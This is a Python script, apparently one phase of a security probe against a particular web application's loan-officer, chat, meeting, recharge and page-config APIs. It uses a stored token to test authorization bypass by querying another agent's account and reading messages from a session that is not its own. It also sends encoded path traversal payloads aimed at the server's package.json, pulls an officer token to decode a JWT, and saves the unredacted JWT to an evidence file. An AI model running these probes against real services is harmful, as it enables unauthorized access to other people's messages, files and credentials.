#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase10 read-only probe: loan-officer / chat-room-product / meeting-app / recharge / api-links / page-config."""
import json, sys, time, base64
sys.path.insert(0, "../phase4")
import bbr_client as c

T = open("token_p10.txt", encoding="utf-8").read().strip()
OUT = {}
LOG = []


def clean(obj, depth=0):
    if isinstance(obj, dict):
        return {k: ("<redacted:%d>" % len(v) if k in ("token", "jwt", "accessToken", "password") and isinstance(v, str) else clean(v, depth + 1)) for k, v in obj.items()}
    if isinstance(obj, list):
        return [clean(x, depth + 1) for x in obj]
    return obj


def req(tag, method, path, token=False, body=None):
    r = c.send(method, path, token=(T if token else None), json_body=body, timeout=25)
    j = c.jbody(r) if r.get("body") else None
    clean_j = clean(j)
    s = json.dumps(clean_j, ensure_ascii=False)
    print(f"{tag:28s} {method:5s} {path[:70]:70s} {r.get('status')} {s[:300]}", flush=True)
    LOG.append({"tag": tag, "method": method, "path": path, "token": token, "status": r.get("status"), "body": clean_j})
    time.sleep(1.35)
    return j


# ---- loan-officer ----
lo = req("lo_list_own", "GET", "/api/loan-officer", token=True)
req("lo_list_agent_kftzc", "GET", "/api/loan-officer?agentAccount=kftzc", token=True)
req("lo_list_id2", "GET", "/api/loan-officer?id=2", token=True)
for pid in (1, 2, 3, 4):
    req(f"lo_by_product_{pid}", "GET", f"/api/loan-officer/by-product?productId={pid}", token=True)
req("lo_public_by_product_9", "GET", "/api/loan-officer/public/by-product?productId=9")

# own officer token -> info / sessions / messages
try:
    items = (lo or {}).get("data") or []
    if items and isinstance(items, list):
        lotok = items[0].get("token")
        print("own officer token len:", len(lotok or ""), flush=True)
        info = req("lo_info_own", "GET", "/api/loan-officer/info?token=" + lotok)
        try:
            jwt = ((info or {}).get("data") or {}).get("jwt") or ""
            p = jwt.split(".")[1]
            payload = json.loads(base64.urlsafe_b64decode(p + "=" * (-len(p) % 4)))
            print("  info jwt payload:", json.dumps(payload, ensure_ascii=False), "len", len(jwt), flush=True)
            OUT["lo_info_jwt_payload"] = payload
            OUT["lo_info_jwt"] = jwt
        except Exception as e:
            print("  jwt decode err", e, flush=True)
        req("lo_sessions_own", "GET", "/api/loan-officer/sessions?token=" + lotok)
        req("lo_messages_other_session", "GET", "/api/loan-officer/messages?token=" + lotok + "&sessionId=pz2026_wbxskft_kftzc&limit=5")
        OUT["lo_officer_token_len"] = len(lotok or "")
except Exception as e:
    print("lo post err", e)

# ---- chat-room-product ----
req("crp_my_pz", "GET", "/api/chat-room-product/my?pageType=pz", token=True)
req("crp_my_pz_cross", "GET", "/api/chat-room-product/my?pageType=pz&agentAccount=kftzc", token=True)
for pt in ("pz", "px", "zz", "goofish", "pzds"):
    req(f"crp_public_kftzc_{pt}", "GET", f"/api/chat-room-product/public?agentAccount=kftzc&pageType={pt}")
req("crp_public_own_pz", "GET", "/api/chat-room-product/public?agentAccount=%40xk5520&pageType=pz")

# ---- meeting-app traversal probes ----
req("ma_download_1", "GET", "/api/meeting-app/download/1")
req("ma_download_trav_a", "GET", "/api/meeting-app/download/..%2f..%2fpackage.json")
req("ma_download_trav_b", "GET", "/api/meeting-app/download/%2e%2e%2f%2e%2e%2fpackage.json")
req("ma_download_trav_c", "GET", "/api/meeting-app/download/..%252f..%252fpackage.json")
req("ma_status_1", "GET", "/api/meeting-app/status/1", token=True)

# ---- recharge / meeting-app / misc ----
req("recharge_status_1_anon", "GET", "/api/recharge/status/1")
req("recharge_status_1_tok", "GET", "/api/recharge/status/1", token=True)
req("recharge_config_tok", "GET", "/api/recharge/config", token=True)
req("meeting_exists_old", "GET", "/api/meeting/exists?meetingId=vqdef2ttjw5c")
req("meeting_my_active", "GET", "/api/meeting/my-active", token=True)

# ---- page-config ----
req("pageconfig_my_pz", "GET", "/api/chat-page-config/my?pageType=pz", token=True)
req("pageconfig_override_list", "GET", "/api/chat-page-config/customer-override?pageType=pz", token=True)
req("pageconfig_override_public_kftzc", "GET", "/api/chat-page-config/customer-override/public?agentAccount=kftzc&pageType=pz&customerName=test")
req("pageconfig_public_kftzc", "GET", "/api/chat-page-config/public?agentAccount=kftzc&pageType=pz")

# ---- api-links / renew / misc ----
req("links_purchased", "GET", "/api/user/api-links/purchased", token=True)
req("links_paid_price", "GET", "/api/user/api-links/paid-price", token=True)
req("renew_userinfo", "GET", "/api/renew/user-info", token=True)
req("renew_packages", "GET", "/api/renew/packages", token=True)
req("blocked_redirect", "GET", "/api/auth/blocked-redirect", token=True)
req("domain_list", "GET", "/api/domain/list", token=True)

json.dump(LOG, open("evidence/p10_ro.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
if OUT:
    json.dump(OUT, open("evidence/p10_lo_jwt.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved", len(LOG), "records")
